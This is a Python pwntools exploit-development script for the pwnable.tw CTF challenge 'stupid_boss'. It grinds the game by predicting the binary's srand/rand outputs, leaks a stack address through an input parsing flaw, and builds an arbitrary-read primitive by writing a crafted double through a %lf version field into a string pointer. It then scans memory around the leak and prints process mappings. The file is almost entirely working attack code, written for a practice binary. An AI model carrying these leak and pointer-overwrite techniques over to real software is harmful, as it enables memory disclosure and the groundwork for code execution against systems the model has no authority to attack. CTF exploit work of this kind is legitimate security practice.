#!/usr/bin/env python3
# stupid_boss exploit dev: grind -> create projects -> stack leak -> arbitrary read scan
import re, time, sys, traceback, struct
from pwn import *
from ctypes import CDLL

context.arch = 'amd64'
context.log_level = 'warn'
context.timeout = 15

BASE = 0x44444444
INC = 4444
libc_c = CDLL('libc.so.6')

RUN = '/home/folly/ctf/pwnable.tw/stupid_boss/run'
LIBS = f'.:{RUN}/root/usr/lib/x86_64-linux-gnu:{RUN}/root/lib/x86_64-linux-gnu'

skills = {'ASM': 0, 'C': 0, 'Ruby': 0, 'Java': 0, 'Python': 0, 'Javascript': 0}
minions = 0
created = {'trojan': False, 'web': False}
p = process([f'{RUN}/ld-2.23.so', '--library-path', LIBS, f'{RUN}/stupid'], cwd=RUN)

def ru(marker, t=15, tag=''):
    data = p.recvuntil(marker, timeout=t)
    if isinstance(marker, (tuple, list)):
        ok = any(m in data for m in marker)
    else:
        ok = marker in data
    if not ok:
        raise RuntimeError(f'recvuntil {marker!r} timed out ({tag}); got {data[-300:]!r}')
    if b'Invalid choice' in data:
        raise RuntimeError(f'menu spam during {tag}: {data[-300:]!r}')
    return data

def sd(data, tag=''):
    p.sendline(data)

def pred_minion(n):
    libc_c.srand(BASE + INC * n)
    return [libc_c.rand() % 5 for _ in range(5)]

def pred_king(t):
    libc_c.srand(t)
    return libc_c.rand() % 5

def fight():
    global minions
    buf = ru(b'Please enter number 1 :', tag='fight-start')
    is_minion = b'King of the' not in buf
    if is_minion:
        minions += 1
        nums = pred_minion(minions)
    for i in range(5):
        if i > 0:
            ru(f'Please enter number {i+1} :'.encode(), tag=f'round{i+1}')
        if is_minion:
            sd(str((nums[i] + 1) % 5).encode())
        else:
            now = time.time(); t = int(now); frac = now - t
            pref = t + 1 if frac > 0.7 else t
            sd(str((pred_king(pref) + 1) % 5).encode())

leaked = []

def handle_creation(kind):
    if kind == 'trojan':
        ru(b'Your choice: ', tag='trojan slot1'); sd(b'2')      # C
        ru(b'Ratio: ', tag='trojan ratio1'); sd(b'+')
        ru(b'Your choice: ', tag='C std'); sd(b'1')
        ru(b'Your choice: ', tag='trojan slot2'); sd(b'1')      # ASM
        ru(b'Ratio: ', tag='trojan ratio2'); sd(b'100')
        ru(b'architecture of the ASM: ', tag='arch'); sd(b'x86')
    else:
        ru(b'Your choice: ', tag='web slot1'); sd(b'1')         # Ruby
        ru(b'Ratio: ', tag='web ratio1'); sd(b'+')
        ru(b'version number: ', tag='ruby ver'); sd(b'2.0')
        ru(b'Your choice: ', tag='web slot2'); sd(b'2')         # Java
        ru(b'Ratio: ', tag='web ratio2'); sd(b'100')
        ru(b'version number: ', tag='java ver'); sd(b'2.0')
    created[kind] = True

def after_fight():
    buf = ru((b'* 1. Check status', b'Here comes the stupid bosses'), tag='after-fight')
    for amt, lang in re.findall(rb'You gain (\d+) (\w+) exp', buf):
        skills[lang.decode()] += int(amt)
    if b'Here comes the stupid bosses' in buf:
        line = p.recvline(timeout=5)
        if b'trojan' in line: kind = 'trojan'
        elif b'website' in line: kind = 'web'
        else: raise RuntimeError(f'unknown boss kind: {line!r}')
        handle_creation(kind)
    ru(b'Your choice: ', tag='main-menu')

def dbl(addr):
    return repr(struct.unpack('<d', struct.pack('<Q', addr))[0])

def show_trojan():
    ru(b'Your choice: ', tag='proj menu'); sd(b'1', tag='show')
    out = ru(b'1. Show project language details', tag='info out')
    ru(b'Your choice: ', tag='proj menu2'); sd(b'3', tag='back')
    ru(b'Your choice: ', tag='main menu')
    return out

def read_cstr(addr):
    # enter trojan change
    sd(b'3'); ru(b'<w/t/m> : '); sd(b't')
    ru(b'Your choice: '); sd(b'2')
    # slot1: C -> Python just_edit, %lf writes version pointer
    ru(b'Your choice: '); sd(b'3')
    ru(b'Ratio: '); sd(b'100')
    ru(b'version number: '); sd(dbl(addr).encode())
    # slot2: ASM -> ASM
    ru(b'Your choice: '); sd(b'1')
    ru(b'Ratio: '); sd(b'100')
    ru(b'architecture of the ASM: '); sd(b'x86')
    out = show_trojan()
    m = re.search(rb'C standard version: (.*?)\nLanguage: ASM', out, re.S)
    if not m:
        raise RuntimeError(f'read parse failed: {out!r}')
    return m.group(1)

def main():
    global minions
    ru(b'Your choice: ', tag='first menu')
    while not (created['trojan'] and created['web']):
        if minions > 80: raise RuntimeError('grind cap')
        sd(b'2'); fight(); after_fight()
    log.warning('BOTH CREATED skills=%s', skills)

    # show both projects to recover the create-time '+' leaks
    sd(b'3'); ru(b'<w/t/m> : '); sd(b't')
    out = show_trojan()
    m = re.search(rb'Ratio: (\d+) %', out); stack_leak = int(m.group(1))
    print('CREATE-TIME STACK LEAK: %#x' % stack_leak)

    # scan the stack around the leak for code pointers
    print('SCAN:')
    for off in range(-0x200, 0x200, 8):
        addr = stack_leak + off
        try:
            v = read_cstr(addr)
        except Exception as e:
            print('  %+#06x: ERR %s' % (off, e))
            break
        q = v + b'\x00' * (8 - len(v)) if len(v) <= 8 else v
        val = struct.unpack('<Q', q[:8].ljust(8, b'\x00'))[0]
        print('  %+#06x [%#x]: %r -> %#x' % (off, addr, v, val))

    print('MAPS:')
    for line in open(f'/proc/{p.pid}/maps'):
        if 'stupid' in line or 'libc.so.6' in line or '[heap]' in line or '[stack]' in line:
            print('   ', line.rstrip())

try:
    main()
except Exception:
    traceback.print_exc(); raise
finally:
    p.close()
